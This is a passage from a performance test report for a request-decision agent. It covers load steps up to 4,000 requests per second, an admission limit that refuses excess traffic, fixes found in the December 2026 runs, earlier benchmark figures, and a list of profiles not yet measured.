| 3,000 | PASS | 0.287 / 0.896 / 2.071 | 0.466 / 2.137 / 5.261 |
| 3,500 | PASS | 0.287 / 0.925 / 2.230 | 0.467 / 2.125 / 5.642 |
| 4,000 | FAIL | 0.351 / 30.5 / 563.6 | 0.589 / 344.0 / 722.1 |

At 4,000 per second every one of the 60,000 requests was answered; 1,515 of them (2.5 percent) were refused with `503` by the admission limit of the agent. The overhead target holds up to 2,000 per second in this run; from 2,500 to 3,500 the p95 holds and the p99 is 2.07 to 2.35.

Before the admission limit existed (K-090) a single observed run of the same step at 4,000 per second completed 30,952 of 60,000 requests, never started 29,048 because 4,096 were already open, and had a p99 of 9 seconds; the output of that run was not kept as a result file. The kept result from before the limit is a step at 2,500 per second that collapsed the same way after a pause of the generator (`reports/performance/local-2500-20261219T100931Z.md`): 28081 of 37500 requests completed, 9419 iterations dropped, end-to-end p99 3135.033 ms.

The engine alone scales less than linearly with cores: a single observed run of `BenchmarkDecideAllowParallel` (`internal/engine/engine_test.go`) on the host gave 2,008, 3,155, 5,073 and 6,712 decisions per second with 1, 2, 4 and 8 processors while the host was busy, with about 150 KB allocated per decision in the rule engine; the output of that run was not kept as a result file. More agents, not more cores per agent, is the way to more throughput; the planning formula of the specification needs the sustainable rate of one replica measured on the target hardware.

## Findings of the load runs of 19 December 2026

| Finding | Effect | Change |
|---|---|---|
| The outcome queue of the decision service was never trimmed, and the deduplication records of outcomes lived 24 hours | The state store of the development stack reached its 256 MB limit after about 190,000 outcomes. From then on `/v1/decide` answered `503`, a route with the failure policy `minimal` passed requests with only the minimal guard, and the adapter profile recorded 244 expected refusals that reached the shop | K-089: queue entries and deduplication records live as long as the decision record, 15 minutes |
| The agent accepted every request at any load | Above its ceiling the open requests grew without bound and latency grew to seconds | K-090: `AGENT_MAX_INFLIGHT`, default 1024, refuses the excess with `503` and `Retry-After` |
| The development stack evaluates alert rules every 2 seconds for every organisation with a site | With the organisations left by test runs the control plane and PostgreSQL used about 3 of 8 cores and moved the latency tail of the agents | K-088: performance runs use the production cadence |
| Parallel evaluation of the rule set in three parts | About 25 percent more processor time, no reliable gain in latency | not adopted |

## Earlier small measurements

These figures come from `docs/test-results.md`. Each is a single run on the development machine, taken with the tools of its stage, and none is comparable with the profiles above.

| Stage | What was measured | Figures | Limits |
|---|---|---|---|
| 02 | `cmd/loadgen -profile local-250`, direct agent entry, in-agent overhead from one agent's histogram delta | 250 per second: p95 1.972 ms, p99 2.476 ms; 1,000 per second: p95 0.405 ms, p99 0.827 ms; 2,000 per second: p95 0.399 ms, p99 0.746 ms; no dropped iteration | one repetition, 15 to 20 seconds, generator on the same virtual machine (K-017) |
| 02 | engine benchmark on the host | allowed search 239 microseconds, 2,504 allocations | single thread, not end to end |
| 05 | `POST /v1/decide`, 2,000 consecutive requests on one connection | p50 0.353 ms, p95 0.555 ms, p99 1.004 ms | closed loop, one client |
| 09 | 600 sequential requests through the lab agent with and without queued provider jobs | baseline p50 1.17 ms, p99 5.85 ms; with 80 queued jobs p50 1.09 ms, p99 2.79 ms | closed loop, one run |
| 10 | engine benchmarks for uploads | 1 MiB multipart decision 0.28 ms, plain query 0.245 to 0.252 ms | in-process, not end to end |

The legacy profiles (`go run ./cmd/loadgen -profile local-250`, used by `make bench`) still work and now run on the same generator library. They measure the direct agent entry with one repetition and are not read by the result reader.

## Not measured

- Every long profile: 8,450 per second for 30 minutes, the surge to 16,900, the scale steps of 25,000, 50,000 and 100,000, the upper target of 200,000 and the two hour endurance run.
- NGINX or Apache straight to the shop, and NGINX or Apache in front of the decision adapter.
- Time spent inside the decision adapter.
- The ceiling of the decision service path, of two agents behind an entry server, and any step longer than 15 seconds.
- JSON bodies of 4 to 16 KiB as accepted traffic.
- Uploads at 50 and 250 per second, and refusal mixes for the response inspection class (they need the shop to answer with non-conforming bodies, which is a global test switch).
- Processor time and memory of NGINX, Apache, the shop and the adapter. The agents' figures are read from their `/metrics` once they export `process_cpu_seconds_total` and `process_resident_memory_bytes` (`internal/telemetry.WriteProcess`).
